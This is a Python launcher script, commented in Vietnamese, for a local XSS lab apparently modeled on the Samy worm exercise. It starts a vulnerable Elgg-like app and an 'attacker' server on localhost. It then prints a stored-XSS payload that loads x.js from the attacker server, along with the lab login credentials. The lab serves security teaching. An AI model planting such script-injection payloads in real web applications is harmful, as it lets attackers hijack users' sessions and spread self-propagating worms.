#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
run_lab.py — Khởi chạy đồng thời 2 server của lab:

    [1] Ứng dụng Elgg có lỗ hổng : http://127.0.0.1:5000
    [2] Web server của attacker  : http://127.0.0.1:8000/x.js
        (dùng exploit.py có sẵn, phục vụ thư mục webroot/)

CÁCH CHẠY:
    python3 lab/run_lab.py
    python3 lab/run_lab.py --app-port 5050 --worm-port 8080
    python3 lab/run_lab.py --no-worm      # chỉ chạy ứng dụng

Dừng: Ctrl + C (script sẽ tắt cả hai tiến trình con).
"""

import argparse
import os
import subprocess
import sys
import threading

for _stream in (sys.stdout, sys.stderr):
    try:
        _stream.reconfigure(encoding="utf-8")
    except (AttributeError, ValueError):
        pass

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
PY = sys.executable


def pump(prefix, proc):
    for line in proc.stdout:
        sys.stdout.write(prefix + line)
        sys.stdout.flush()


def main(argv=None):
    parser = argparse.ArgumentParser(description="Chạy lab XSS (app + attacker server).")
    parser.add_argument("--app-port", type=int, default=5000)
    parser.add_argument("--worm-port", type=int, default=8000)
    parser.add_argument("--bind", default="127.0.0.1")
    parser.add_argument("--no-worm", action="store_true", help="Không chạy server attacker")
    args = parser.parse_args(argv)

    app = subprocess.Popen(
        [PY, "lab/app.py", "--port", str(args.app_port), "--bind", args.bind],
        cwd=ROOT, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
        text=True, encoding="utf-8", bufsize=1,
    )
    threading.Thread(target=pump, args=("[app]  ", app), daemon=True).start()

    worm = None
    if not args.no_worm:
        worm = subprocess.Popen(
            [PY, "exploit.py", "--port", str(args.worm_port), "--bind", args.bind,
             "--dir", "webroot"],
            cwd=ROOT, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
            text=True, encoding="utf-8", bufsize=1,
        )
        threading.Thread(target=pump, args=("[worm] ", worm), daemon=True).start()

    host = "localhost" if args.bind in ("0.0.0.0", "127.0.0.1") else args.bind
    print("=" * 74)
    print("  LAB XSS ĐÃ CHẠY")
    print("  Ứng dụng (nạn nhân) : http://%s:%d/" % (host, args.app_port))
    if worm:
        print("  Worm server (attacker): http://%s:%d/x.js" % (host, args.worm_port))
        payload = "<script src=http://127.0.0.1:%d/x.js></script>" % args.worm_port
        print("  Payload Brief description (%d ký tự):" % len(payload))
        print("    " + payload)
    print("  Tài khoản: samy / alice / boby — mật khẩu: seed")
    print("  Đặt lại dữ liệu: http://%s:%d/lab/reset" % (host, args.app_port))
    print("  Ctrl+C để dừng cả hai server.")
    print("=" * 74)
    sys.stdout.flush()

    try:
        app.wait()
    except KeyboardInterrupt:
        print("\n[run_lab] Đang dừng lab...")
    finally:
        for proc in (app, worm):
            if proc and proc.poll() is None:
                proc.terminate()
                try:
                    proc.wait(timeout=3)
                except subprocess.TimeoutExpired:
                    proc.kill()
        print("[run_lab] Đã dừng.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
